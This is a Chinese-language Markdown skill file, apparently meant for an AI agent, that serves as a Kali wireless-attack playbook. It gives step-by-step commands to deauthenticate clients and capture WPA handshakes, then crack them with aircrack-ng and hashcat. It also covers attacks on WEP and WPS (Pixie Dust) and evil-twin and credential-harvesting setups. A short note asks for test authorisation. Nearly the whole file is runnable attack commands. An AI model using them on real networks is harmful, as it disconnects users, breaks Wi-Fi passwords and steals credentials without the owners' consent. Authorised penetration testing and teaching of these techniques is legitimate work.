---
disable-model-invocation: true
name: hs-kali-kali-wireless-skill
description: "Kali 无线攻击套件（aircrack-ng 全家桶）｜# Kali 无线攻击套件（aircrack-ng 全家桶）"
metadata:
  tags: "kali,无线攻击套件,aircrack-ng,全家桶,kali-wireless,skill,md"
  category: "kali"
---

# Kali 无线攻击套件（aircrack-ng 全家桶）

## 标准流程（WPA/WPA2-PSK）

```bash
# 0. 看网卡与支持模式
iw dev                                    # 列出无线接口
airmon-ng                                 # 检测干扰进程

# 1. 开监听模式
airmon-ng start wlan0                     # 生成 wlan0mon
# 网卡芯片推荐：Atheros AR9271 (alfa awus036nha) / RT3070 (awus036h)

# 2. 扫描 AP
airodump-ng wlan0mon                      # 全信道扫描
airodump-ng wlan0mon --band abg -w /loot/scan    # 落盘
# 锁定目标（记录 BSSID + 信道 + 加密类型）
airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w /loot/cap wlan0mon

# 3. 打包（等 4 次握手；或主动踢下线触发重连）
aireplay-ng -0 5 -a <AP_MAC> -c <CLIENT_MAC> wlan0mon   # deauth 5 次
# 观察 airodump 右上角：WPA handshake: XX:XX 出现即抓到

# 4. 破解
aircrack-ng -w /usr/share/wordlists/rockyou.txt -b <AP_MAC> /loot/cap-01.cap
# 配合 hashcat（转换 cap → hc22000）：
hcxpcapngtool /loot/cap-01.cap -o /loot/hash.hc22000
hashcat -m 22000 /loot/hash.hc22000 rockyou.txt
```

## WPA3 / PMF 环境下

```bash
# SAE 不再传握手；用 Dragonblood 时序侧信道（hashcat -m 22000 部分支持 SAE）
# 降级思路：AP 兼容模式开 WPA2 混合 → 按 WPA2 流程
hcxtools 全家桶：hcxdumptool / hcxpcapngtool / hcxpsktool（生成猜测词表）
```

## WEP（老旧设备）

```bash
airodump-ng -c 6 --bssid XX -w wep wlan0mon
aireplay-ng -3 -b XX -h <本机mac> wlan0mon   # ARP 重放加速 IV
aircrack-ng wep-01.cap                       # IV 到 4 万+ 基本必破
```

## WPS

```bash
reaver -i wlan0mon -b <AP_MAC> -vv           # Pixie Dust 无字典秒破（ vulnerable AP）
airgeddon -i wlan0mon                        # 全流程交互式瑞士军刀
```

## 伪装 / 中间人（授权红队）

```bash
hostapd-wpe /usr/share/doc/hostapd-wpe       # 伪造企业级 AP 收凭据
wifipumpkin3                                 # 邪恶双胞胎一体机
dnsspoof -i wlan0mon / responder -I wlan0mon # 配合内网欺骗
```

## 纪律

- 必须确认测试授权的 SSID/BSSID；deauth 影响真实用户，控制在最小次数
- 网卡要支持监听+注入（`aireplay-ng -9 wlan0mon` 自检注入）
- 虚拟机里 USB 网卡要直通（VMware/VirtualBox USB 控制器挂载）
- 所有 cap/哈希落 /root/loot/wifi/<ssid>/
